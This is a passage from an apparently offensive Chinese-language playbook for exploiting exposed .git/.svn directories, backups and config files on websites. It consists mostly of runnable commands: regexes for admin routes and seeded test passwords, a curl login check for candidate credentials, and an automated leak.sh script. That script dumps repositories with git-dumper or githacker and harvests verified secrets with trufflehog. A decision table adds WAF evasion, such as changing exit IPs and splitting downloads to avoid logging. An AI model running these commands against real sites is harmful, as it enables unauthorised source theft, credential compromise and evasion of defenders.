rg -a -n --pcre2 "(app|router)\.(get|post|use|all)\(\s*['\"]/" "[OUT]/git" | head -60     # Express
rg -a -n --pcre2 "url\(r?['\"]\^?" "[OUT]/git" | head -40                                 # Django
rg -a -n --pcre2 "['\"]/(admin|internal|debug|manage|ops|actuator|console|api/v[0-9]/internal)[^'\"]*" \
   "[OUT]/git" | sort -u | head -60
rg -a -n --pcre2 "(is_admin|isAdmin|role)\s*==\s*(false|0|'user')" "[OUT]/git" | head -30
```
### 7.4 组件版本 → CVE

```bash
rg -a -n '"version"' "[OUT]/git"/*/{package,composer}.json 2>/dev/null | head -20
rg -a -nE '^[A-Za-z0-9_.-]+==[0-9]' "[OUT]/git"/*/requirements.txt 2>/dev/null | head -20
osv-scanner -r "[OUT]/git"; trivy fs --scanners vuln --format table "[OUT]/git"
retire --path "[OUT]/http/js" --outputformat json; syft "[OUT]/git" -o json > sbom.json; grype sbom:sbom.json -o table | head -40
grep -i '<产品名>' ~/.dsh/tgsec-kb/INDEX.md        # 版本串回知识库定位利用卡
```

```bash
# 变体 A：三种清单各自解析（格式差异大，一条 grep 套不通）
jq -r '(.dependencies // {}) + (.devDependencies // {}) | to_entries[] | "\(.key) \(.value)"' "[OUT]/git"/*/package.json 2>/dev/null | sort -u > versions.tsv
jq -r '(.require // {}) + (.require-dev // {}) | to_entries[] | "\(.key) \(.value)"' "[OUT]/git"/*/composer.json 2>/dev/null | sort -u >> versions.tsv
rg -a -nE '^[A-Za-z0-9_.-]+==[0-9][^#\s]*' "[OUT]/git" -g 'requirements*.txt' | sed 's/.*://' >> versions.tsv
# 变体 B：直接对解出的源码树打 SCA，比手抄版本准（会读 lock 与 vendor）
trivy fs --scanners vuln --severity CRITICAL,HIGH --format json -o "[OUT]/09-intel/trivy.json" "[OUT]/git"
osv-scanner -r --format json "[OUT]/git" > "[OUT]/09-intel/osv.json" 2>/dev/null
jq -r '.Results[]?|.Vulnerabilities[]?|"\(.VulnerabilityID)\t\(.Package.Name)\t\(.Package.Version)"' "[OUT]/09-intel/osv.json" 2>/dev/null | sort -u | head -40
# 变体 C：版本串回知识库定位利用卡
grep -i '<产品名>' ~/.dsh/tgsec-kb/INDEX.md | head -5
```

### 7.5 测试账号

```bash
rg -a -niE --pcre2 "(test|demo|dev|guest|temp|admin)[a-z0-9_]{0,6}['\"]?\s*[:=,]\s*['\"][^'\"]{3,32}['\"]" "[OUT]/git" | head -40
rg -a -niE --pcre2 "(password|passwd|pwd)\s*[:=]\s*['\"](admin|123456|test|demo|root|qwerty|P@ssw0rd)" "[OUT]/git" | head -30
rg -a -n --pcre2 "INSERT INTO .{0,40}(user|admin|account)s?" "[OUT]/git"/*.sql 2>/dev/null | head -10
rg -a -n --pcre2 "(admin|root|test).{0,20}(md5|sha1|bcrypt)" "[OUT]/git" | head -20
```
候选账号先单账号单口令试一个，不撞库；命中后再按该账号权限面展开。

```bash
# 变体 A：SQL 种子里的明文账号（比源码注释可信）
rg -a -n --pcre2 "(INSERT|REPLACE)\s+INTO\s+[\`'\"]?(user|users|admin|admins|account|accounts|member)s?[\`'\"]?" \
   "[OUT]/git" | head -20
rg -a -n --pcre2 "['\"]?(admin|root|test|demo|guest)['\"]?\s*,\s*['\"]?[a-f0-9]{32}" "[OUT]/git" | head -20
# 变体 B：框架种子与迁移文件（默认口令集中地：Seeder / fixtures / migrations）
rg -a -ni --pcre2 "(email|username|login)\s*=>\s*['\"][^'\"]+['\"][^\n]{0,40}['\"]password['\"]\s*=>" "[OUT]/git" | head -20
rg -a -l --pcre2 "(Seeder|seeders|fixtures|factories|migrations|data\.sql)" "[OUT]/git" | head -20
# 变体 C：哈希形态决定下一步（MD5 先查库，bcrypt/argon2 直接放弃爆破转撞库）
rg -a -no --pcre2 '\$2[aby]\$\d{2}\$[./A-Za-z0-9]{53}' "[OUT]/git" | head -10
rg -a -no --pcre2 '\b[a-f0-9]{32}\b' "[OUT]/git" -g '*.sql' | head -10
# 候选先单点验一次，别开喷洒（一个 200 就够定成败，喷洒只会烧账号）
curl -s -i -A '[UA]' -d 'username=[U]&password=[P]' "[URL]/login" | head -20
```

---
## 八、自动化
### 8.1 一条命令跑完：探测 → 下载 → 扫密钥 → 归档

```bash
#!/usr/bin/env bash
# leak.sh [DOM]；输出全落 [OUT]/[DOM]/
set -u; D="${1:?usage: leak.sh domain}"; O="[OUT]/$D"; UA='[UA]'
mkdir -p "$O"/{00-meta,01-probe,02-http,03-git,04-archives,05-config,07-secrets,08-verify,09-intel}
curl -s -A "$UA" "https://$D/" -o "$O/00-meta/index.html"
BASE=$(sha256sum "$O/00-meta/index.html" | cut -d' ' -f1); echo "$BASE" > "$O/00-meta/fallback.sha256"
for p in .git/HEAD .git/config .svn/wc.db .svn/entries .hg/requires .bzr/branch-format; do
  printf '%s\t' "$p" >> "$O/01-probe/vcs.tsv"
  curl -s -A "$UA" -m 8 -o "$O/01-probe/$(echo $p|tr '/' '_')" -w '%{http_code}\t%{size_download}\n' \
       "https://$D/$p" >> "$O/01-probe/vcs.tsv"; done
ffuf -s -u "https://$D/FUZZ" -w [WORDLIST] -mc 200,206 -t 20 -rate 30 -H "User-Agent: $UA" \
     -of json -o "$O/02-http/ffuf.json"
jq -r '.results[].url' "$O/02-http/ffuf.json" 2>/dev/null | sort -u | while read -r u; do
  f="$O/02-http/$(echo "$u"|md5sum|cut -c1-10)"; curl -s -A "$UA" "$u" -o "$f"
  [ "$(sha256sum "$f"|cut -d' ' -f1)" = "$BASE" ] && rm -f "$f" || echo "$u" >> "$O/02-http/real.txt"; done
grep -q 'ref: refs/heads' "$O/01-probe/.git_HEAD" 2>/dev/null && {
  git-dumper -j 6 -r 3 --user-agent "$UA" "https://$D/.git/" "$O/03-git/$D" \
  || githacker --brute --url "https://$D/.git/" --output-folder "$O/03-git"; }
trufflehog filesystem "$O" --json --no-update > "$O/07-secrets/trufflehog.jsonl" 2>/dev/null
jq -r 'select(.Verified==true)|[.DetectorName,.Raw]|@tsv' "$O/07-secrets/trufflehog.jsonl" > "$O/08-verify/verified.tsv"
rg -a -n --pcre2 -f secrets.re "$O" > "$O/07-secrets/regex-hits.txt"
rg -a -no --pcre2 '\b(10|192\.168|172\.(1[6-9]|2[0-9]|3[01]))\.[0-9.]+\b' "$O" | cut -d: -f2- | sort -u > "$O/09-intel/internal-ips.txt"
echo "[+] done → $O"
```
### 8.2 归档结构（按域名/路径存，跨目标可对账）

```text
[OUT]/[DOM]/
├── 00-meta/      index.html, fallback.sha256, scope.md, timeline.md, headers/
├── 01-probe/     vcs.tsv + 探针原始响应（按路径命名）
├── 02-http/      ffuf.json, real.txt（去伪 URL）, js/（bundle + index.txt）
├── 03-git/       [DOM]/ 完整仓库；svn/ hg/ bzr/ 各一层
├── 04-archives/  www.zip, dump.sql.gz（只存原始包，sha256 记 00-meta/hashes.txt）
├── 05-config/    .env, config.php.bak, wp-config.php.bak, sftp.json
├── 07-secrets/   trufflehog.jsonl, gitleaks-*.json, regex-hits.txt
├── 08-verify/    verified.tsv + 每个 key 的验活原始响应
└── 09-intel/     internal-ips.txt, endpoints.txt, versions.tsv, accounts.tsv
```
命名规则：`02-http` 用 URL 的 md5 前 10 位命名，`real.txt` 保留原 URL，两者靠 md5 对齐；解压产物从 `04-archives` 分流到 `05-config`/`03-git`。

---
## 九、决策表

前三条永远先做，成本 3 个请求。

| # | 现场特征 | 判断 | 第一动作 |
|---|---|---|---|
| 1 | `/.git/HEAD` 200 且 body `ref: refs/heads/` | 确认泄露 | `git-dumper -j 8` 全量拉，再 `trufflehog git` |
| 2 | `/.git/HEAD` 403 但 `/.git/config` 200 | 目录禁列、文件可读 | 跳过 `wget -r`，直接 `githacker --brute` |
| 3 | 任意路径 200 + 同体积（sha256 等于首页） | SPA fallback | 先立 `fallback.sha256`，之后全按首字节判 |
| 4 | `/.git/` 回 `Index of /` | 目录列表开启 | `wget -r -np -nH --cut-dirs=1` 整目录拖，本地 `git checkout` |
| 5 | `config` 有 remote url 但 `objects/` 404 | 半泄露 | 转场打自建 GitLab `/api/v4/projects?per_page=100` |
| 6 | 技术栈 PHP（`X-Powered-By`/`index.php` 可达） | 同名后缀命中率最高 | `index.php.bak\|~\|.swp\|.save` 四连，再 `www.zip`/`db.sql` |
| 7 | Java/Spring（`/actuator` 或 `JSESSIONID`） | 配置与包优先 | `application-prod.yml` → `*.jar`/`*.war` → `heapdump` → `/actuator/env` |
| 8 | ASP.NET（`X-AspNet-Version`） | 配置与二进制优先 | `web.config` → `appsettings.json` → `/bin/*.dll` → `/elmah.axd` |
| 9 | Node/SPA（`asset-manifest.json`/`_next/`） | 备份字典低效 | `.js.map` + `asset-manifest.json` + `.env` + `.npmrc` |
| 10 | 403 且 body 恒为同一小块（WAF 拦截页） | 出口 IP 已被盯 | 换兄弟域名/别名域名或换出口 IP，别在同路径硬撞 |
| 11 | 响应 206 Partial Content | 支持 Range | 大包分段：`curl -r 0-10485759`，避免单连接超时被记 |
| 12 | `/.svn/wc.db` 200 且 `file` 认 SQLite | 确认泄露 | 读 `NODES` → 按 checksum 拉 `pristine/*.svn-base` 拿明文 |

优先级口诀：`.git`/`.svn` 先于备份包（体积小、可增量、带历史）→ 同名后缀先于凭空猜名 → 配置文件先于压缩包（几百字节换库口令）→ 压缩包最后（体积大、易被封、易触发流量告警）。

收工前三验收：① 每个真泄露都有首字节/指纹证据落在 `01-probe`；② 每个 key 都有验活响应落在 `08-verify`（401 标注为字符串匹配，不计战果）；③ 源码库落地后 `git log --all` 至少读得出 1 个 commit，否则回 §1.3 手工 walk。
